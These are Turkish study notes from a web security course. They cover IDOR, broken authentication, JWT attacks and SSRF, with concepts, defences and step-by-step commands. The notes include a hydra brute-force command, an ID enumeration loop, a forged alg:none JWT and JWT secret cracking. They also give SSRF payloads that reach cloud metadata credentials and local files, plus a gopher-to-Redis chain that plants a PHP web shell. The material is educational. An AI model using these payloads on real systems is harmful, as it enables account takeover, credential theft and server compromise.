# Hafta 8 — Erişim, Kimlik Doğrulama ve Sunucu Taraflı Açıklar

Bu hafta konu, **"sen gerçekten o kişi misin, bu kaynağa erişebilir misin, ve sunucuya kimin adına istek yaptırıyorsun?"** sorularının yanlış cevaplanması. Dört eğitim işledim: **IDOR** (yetki kontrolü eksikliği), **Broken Authentication** (kimlik doğrulama hataları), **JWT** zafiyetleri ve **SSRF** (sunucu taraflı istek sahteciliği). İlk üçü OWASP'ın **A01 Broken Access Control** ve **A07 Identification & Authentication Failures**, SSRF ise **A10 Server-Side Request Forgery** başlığına giriyor.

Bu hafta notları sadece kavram değil; **kullandığım/kullanılan komutları ve adım adım uygulama yöntemlerini** de içeriyor. (Gerçek hedef adresleri, flag ve parolalar gizlilik için `HEDEF` / örnek değerlerle değiştirildi.)

---

## 1. IDOR (Insecure Direct Object Reference)

### Kavram
Uygulama bir nesneye (fatura, sipariş, kullanıcı) **doğrudan ve tahmin edilebilir bir referansla** (`id=1234`) erişim veriyor, ama o nesnenin **oturumdaki kullanıcıya ait olup olmadığını denetlemiyor**. Referansı değiştirince başkasının verisine ulaşılıyor. Kök sebep: **kimlik doğrulama var ama yetkilendirme (authorization) yok.**

OWASP geçmişi: 2007'de A4 (IDOR) → 2017'de "Broken Access Control" → 2021'de **A01**.

### Nasıl tespit/sömürü edilir — uygulama adımları

**a) URL parametresi manipülasyonu**
```
https://HEDEF/profile?id=1001   →   https://HEDEF/profile?id=1002
```
`id` değiştirilince başka kullanıcının profili geliyorsa IDOR var.

**b) POST gövdesi / gizli (hidden) alan**
Kimlik her zaman URL'de olmaz; form gövdesinde de gelebilir:
```
POST /settings/password HTTP/1.1
Content-Type: application/x-www-form-urlencoded

account=1701&new_password=Yeni.Sifre1
```
`account` değerini başka bir hesabın numarasıyla değiştir (Burp ile yakala ya da DevTools'ta `hidden` alanı düzenle) → sunucu sahiplik kontrolü yapmıyorsa o hesabın şifresi değişir → **account takeover**.

**c) İstemci tarafı değeri (DevTools ile)**
Fiyat/limit gibi değerler `hidden` alanda istemciden geliyorsa düzenlenebilir:
- F12 → Seç (sol üst ok) → ilgili alanı seç → sağdaki DOM'da `hidden` olan alanı bul (ör. `value="300"`) → çift tıkla, `10` yap → formu gönder. Sunucu değeri tekrar doğrulamıyorsa kabul eder.

**d) Mass IDOR Enumeration (toplu tarama)**
Sıralı ID'lerde tek tek değil toptan çek:
```bash
for id in $(seq 1 500); do
  curl -sk "https://HEDEF/invoice?invoice_id=$id" -o "invoice_$id.html"
done
```
Burp **Intruder** veya ffuf ile de aynısı yapılır; dönen yanıtların boyutu/kodu farklıysa geçerli kayıt bulunmuştur.

### Korunma
- **Her nesne erişiminde sahiplik kontrolü** (nesnenin `user_id`'si oturum kullanıcısıyla eşleşmeli).
- Sıralı ID yerine **tahmin edilemez referans (UUID)** — ama bu tek başına yetmez, yetki kontrolünün yerine geçmez. (`md5(id)` koruma sağlamaz, hesaplanabilir.)
- **Veri azaltma:** uçtan sadece gereken alanları döndür.
- Şüpheli/tekrarlayan isteklerin loglanması ve izlenmesi.

---

## 2. Broken Authentication

### Kavram
Kimlik doğrulama mekanizmasındaki zafiyet/yanlış yapılandırma → yetkisiz erişim. **Authentication = sen kimsin? / Authorization = neye erişebilirsin?** Bu bölüm authentication tarafının kırılması.

### Teknikler — uygulama adımları

**a) Default Credentials (varsayılan kimlik bilgileri)**
Bir giriş paneli görünce önce klasikleri dene:

| Kullanıcı | Parola | Sık görüldüğü yer |
|---|---|---|
| admin | admin / password / 1234 | Yönetim panelleri, modem, IP kamera |
| root | root / toor | Linux, gömülü cihazlar, eski Kali |
| administrator | password | Windows uygulamaları |
| tomcat | tomcat | Apache Tomcat Manager |
| postgres | postgres | PostgreSQL |
| sa | *(boş)* | MS SQL Server (eski) |

Daha geniş liste: SecLists → `Passwords/Default-Credentials`.

**b) Username Enumeration (kullanıcı adı belirleme)**
Sistem geçerli/geçersiz kullanıcıya **farklı mesaj** veriyorsa kullanıcı adları ayıklanır:
- ❌ Sızdıran: *"Invalid username."* / *"The username is correct, but the password is incorrect."*
- ✅ Güvenli: *"Login failed; invalid username or password."* (tek tip mesaj)
- Aynı sızıntı **parola sıfırlama** formunda da olur (*"link gönderildi"* vs *"bu kullanıcı yok"*).

**c) Brute-Force (koruma eksikliği)**
Rate limit / hesap kilitleme / CAPTCHA yoksa otomatik denenir:
```bash
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt \
  HEDEF http-post-form "/login:username=^USER^&password=^PASS^:F=Invalid"
```
`F=Invalid` → başarısız girişteki metni belirtir; o metin dönmezse parola bulunmuştur.

**d) Weak Cookies (zayıf çerezler)**
Sunucuda tutulması gereken değer (rol, kod) çerezde, çoğu zaman sadece Base64 ile:
```
Set-Cookie: role=Z3Vlc3Q%3D; path=/
```
`%3D` = `=` (URL kodu). Base64 çöz/kodla:
```bash
echo 'Z3Vlc3Q=' | base64 -d     # guest
echo -n 'admin' | base64        # YWRtaW4=
```
Sunucu çerezi doğrulamadan kullanıyorsa `role` çerezini `YWRtaW4=` yapıp yetki yükseltilir.
**Önlem:** rolü sunucu oturumunda tut, çerezde sadece rastgele session ID; değeri `HttpOnly`, `Secure`, `SameSite` bayraklarıyla koru; gerekirse HMAC ile imzala.

**e) Mass Assignment / Object Injection**
Form verisi doğrudan nesneye toplu atanıyorsa, beklenmeyen alan eklenir:
```
user_data[username]=ali&user_data[password]=Parola.1&user_data[is_admin]=1
```
`is_admin=1` → PHP bunu `true` kabul eder → yetki yükselme.
**Önlem:** **white-list** (yalnızca izin verilen alanlar: Rails `permit(:username,:email)`), güvenli atama, ORM koruması.

**f) Execution After Redirect (EAR)**
`header("Location: login.php")` sonrasında `exit`/`die` yoksa betik çalışmaya devam eder; korunan içerik **yönlendirme yanıtının gövdesinde** gider. Tarayıcı hemen yönlendirdiği için görünmez ama yanıtın içindedir. Yönlendirmeyi **izlemeden** oku:
```bash
curl -i http://HEDEF/dashboard.php      # -L YOK, -i başlıkları+gövdeyi gösterir
```
Burp'te de HTTP history → ilgili istek → **Response** sekmesinden okunur.
**Önlem:** yönlendirmeden hemen sonra `exit;`.

### Genel korunma
Güçlü parola politikası · **MFA** · güvenli oturum yönetimi (rastgele session ID, `Secure`+`HttpOnly`, idle timeout) · rate limit + hesap kilitleme · tek tip hata mesajı.

---

## 3. JWT (JSON Web Token) Zafiyetleri

### Kavram
JWT = `header.payload.signature`, üç parça **nokta** ile ayrılı, her biri **Base64URL** ile kodlu (şifreli değil!). İmza, token'ın değişmediğini doğrular.
- **Header:** `{"alg":"HS256","typ":"JWT"}`
- **Payload:** `{"sub":"123","role":"user","exp":...}`
- **Signature:** header+payload'ın anahtarla imzası.

🔑 Kritik: header ve payload **şifreli değil**, anahtar bilinmeden okunur/değiştirilir. Güvenlik tamamen **imza doğrulamasında**.

Token nerede? Çerezde ya da `Authorization: Bearer ...` başlığında; `eyJ` ile başlar. F12 → Application/Storage > Cookies veya Burp'te yakalanan istek.

### Saldırılar — uygulama adımları

**a) `none` algoritması saldırısı**
Sunucu `alg:none`'ı kabul ederse imza hiç doğrulanmaz:
1. Payload'ı çöz, istediğin alanı değiştir:
```bash
echo -n '{"sub":"123","role":"admin"}' | base64 | tr '+/' '-_' | tr -d '='
```
2. Header'ı `{"alg":"none","typ":"JWT"}` yap (aynı yolla kodla).
3. Birleştir, **imza boş ama sondaki nokta kalır**:
```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjMiLCJyb2xlIjoiYWRtaW4ifQ.
```
4. Çerez/`Authorization` değerini bununla değiştir, isteği yolla. (`None`, `NONE` varyasyonlarını da dene — bazı kütüphaneler sadece küçük harf `none`'ı engeller.)

**b) Zayıf imza anahtarı kırma (HS256)**
Anahtar zayıf bir parola ise (secret, 123456…) kırılır:
```bash
hashcat -a 0 -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
```
(`jwt.txt` → token'ın tamamı.) `jwt_tool` ya da PyJWT ile sözlük denemesi de yapılır. Anahtar bulununca istediğin payload'ı **geçerli imzayla** üretebilirsin.

**c) Algoritma karışıklığı (RS256 → HS256)**
Sunucu RS256 beklerken HS256'yı da kabul ediyorsa, **public key'i HMAC secret'ı gibi kullanıp** token imzalanır:
1. Public key'i al: `GET /jwks.json` veya `/.well-known/jwks.json`.
2. JWK'yı PEM'e çevir (Burp JWT Editor).
3. `alg`'yi `HS256` yap, payload'ı değiştir.
4. Token'ı public key'i secret olarak kullanarak HS256 ile imzala (jwt_tool / Burp JWT Editor).

**d) Header parametre enjeksiyonları**
Saldırganın kontrol ettiği başlık alanları:
- **`jwk`** — token içine kendi public key'ini gömüp kendi anahtarınla imzalama (Burp → Attack → *Embedded JWK*).
- **`jku`** — kendi sunucundaki JWK Set URL'ini gösterme.
- **`kid`** — path traversal: `"kid":"../../../../../../dev/null"` → boş dosyayı anahtar yapıp boş anahtarla imzalama (Burp'te `k=AA==`). `kid` SQL injection vektörü de olabilir.

### JWT payload'ı ile IDOR
Payload'daki kullanıcı alanı (`sub`/`user_id`) başka değere çevrilir. Kimlikler çoğu kez sıralıdır; **admin genelde ilk hesap = en küçük ID**, denemelere `1` / `1000`'den başla. `exp` geçmişte olmamalı (yoksa reddedilir).

### Korunma
- **Asimetrik algoritma (RS256)** ve sunucuda **`alg` allow-list** (yalnız izin verilen algoritma).
- Güçlü, rastgele anahtar; güvenli saklama (env var / HSM / KMS), düzenli rotasyon.
- **Kısa `exp`** (ör. 15 dk); imza + `exp` + `iss`/`aud` doğrulaması.

### Araçlar
`jwt_tool` · `jwt-pwn` · `jwtXploiter` · `hashcat (-m 16500)` · [jwt.io](https://jwt.io) · [token.dev](https://token.dev) · CyberChef · Burp **JWT Editor** uzantısı.

---

## 4. SSRF (Server-Side Request Forgery)

### Kavram
Sunucuyu kandırıp **onun adına başka sistemlere istek yaptırmak.** Uygulama, kullanıcının verdiği bir URL'den veri çekiyor ve bunu doğrulamıyorsa; saldırgan o URL'yi iç ağ adresleriyle değiştirir. Sunucu bir **proxy** gibi kullanılır → güvenlik duvarı ve ağ segmentasyonu atlatılır. OWASP **A10**.

### Nerede bulunur
URL'den veri içe aktarma (avatar `avatar_url=`), webhook'lar, URL→PDF/rapor üreticileri, arka uç API çağrıları (`storeApi=...`). Her zaman form alanı değil; `/media/fetch?src=https://...` gibi adresler sayfa kaynağında (Ctrl+U) veya Network sekmesinde aranır.

### Tespit/sömürü — adımlar

**a) Temel test (localhost'a istek)**
```
GET /loadImage?image_url=http://127.0.0.1/
```
Sunucunun kendi içeriğini ("It works!", bir login paneli) döndürmesi zafiyeti kanıtlar. "Connection refused"/"Invalid format" hataları bile ipucudur.

**b) İç ağ / port tarama**
```
http://127.0.0.1:8080        # açık port → banner/HTML; kapalı → connection refused; filtreli → timeout
http://192.168.1.5  /  http://10.0.0.5
```
Cevabın boyutu/süresi farkı açık portu ele verir.

**c) Farklı URL şemaları**
```
file:///etc/passwd                         # yerel dosya oku
dict://127.0.0.1:6379/INFO                 # Redis'e bilgi sorgusu
gopher://127.0.0.1:6379/_<RESP payload>    # ham TCP → Redis'e komut (çoğu zaman blind)
```
`gopher://` RESP protokolünde satır sonu `%0d%0a`; başa dolgu `_` konur.

**d) Bulut metadata servisi (en tehlikelisi)**
```
AWS:   http://169.254.169.254/latest/meta-data/iam/security-credentials/<rol>
GCP:   http://metadata.google.internal/computeMetadata/v1/...   (Header: Metadata-Flavor: Google)
Azure: http://169.254.169.254/metadata/instance?api-version=...  (Header: Metadata: true)
```
Geçici IAM kimlik bilgileri (AccessKey/Secret/Token) çalınır → bulut hesabı ele geçirilir. (AWS IMDSv2 token istediği için salt-GET SSRF ile çoğu zaman engellenir.)

**e) Filtre atlatma**
`localhost` engelliyse → `127.0.0.1`, `[::]`, `http://0`, ondalık/hex IP gösterimi, `http://evil.com@good.com`, ve **DNS rebinding** (alan adı önce güvenli IP'ye, istek anında `127.0.0.1`'e çözülür → IP kara listesini atlatır).

### SSRF → RCE (korumasız Redis)
Parolasız iç Redis'e `gopher://` ile komut zinciri gönderilir: `FLUSHALL` → `SET shell "<?php ... ?>"` → `CONFIG SET dir /var/www/html/` → `CONFIG SET dbfilename shell.php` → `SAVE`. Sonuç: web kök dizininde web shell → `shell.php?cmd=...` ile komut çalıştırma.

### Zafiyetli kod işaretleri
PHP `file_get_contents($_GET['url'])`, `curl_exec()`; Python `requests.get(url)`, `urllib`. Kullanıcı girdisi doğrulanmadan kaynak-getirme fonksiyonuna gidiyorsa SSRF var.

### Korunma
- **Allow-list** (yalnız izin verilen alan adları) — en etkili yol.
- `parse_url()`/`urlparse()` ile `host` ayrıştır, `http://a@b` oyunlarını kır.
- Çözümlenen IP **iç ağ aralığında mı** kontrol et (`10/8`, `172.16/12`, `192.168/16`, `127/8`, `169.254/16`).
- Gereksiz şemaları (`file`, `gopher`, `dict`) kapat; yönlendirmeleri takip etme.
- **DNS rebinding uyarısı:** IP kontrolünü yapıp sonra alan adını yeniden çözen kod güvenli değil — istek **kontrol edilen IP'ye** yapılmalı.

### Araçlar
Burp **Collaborator** (blind/out-of-band SSRF) · `SSRFmap` · `Nuclei` · PayloadsAllTheThings (SSRF) · PortSwigger URL-validation-bypass cheat sheet.

---

## Önemli Çıkarımlar
- **Kimlik doğrulama ≠ yetkilendirme.** IDOR tam olarak "giriş yaptın ama bu kayıt senin mi?" kontrolünün eksikliği.
- **İstemciden gelen hiçbir şeye güvenme:** URL parametresi, hidden form alanı, çerez, JWT payload'ı — hepsi değiştirilebilir. Doğrulama **sunucuda** olmalı.
- **Base64 ≠ şifreleme.** Çerez ve JWT değerleri anahtarsız okunur/yazılır; gizlilik sağlamaz.
- JWT'de tüm güven **imzada**: `none`'ı kabul etmek, zayıf secret, ya da `alg` doğrulamamak token'ı taklit edilebilir yapar.
- Farklı hata mesajı vermek bile (username enumeration) saldırıya bilgi sızdırır — **tek tip mesaj** kullan.
- **SSRF**'de sunucu senin silahın olur: güvenlik duvarının arkasını, `localhost`'u ve bulut metadata'sını senin yerine görür. Kaynak-getiren her URL parametresi şüphelidir; savunma **allow-list + iç IP engeli**.

> *Not: Sınav cevapları, parolalar ve flag'ler gizlilik için burada paylaşılmaz — yalnızca kavramlar, komutlar ve yöntemler anlatılır.*

## Durum
Hafta 8 işleniyor — IDOR, Broken Authentication, JWT ve SSRF konuları tamamlandı. (Sınavlar yapıldıkça güncellenecek.)
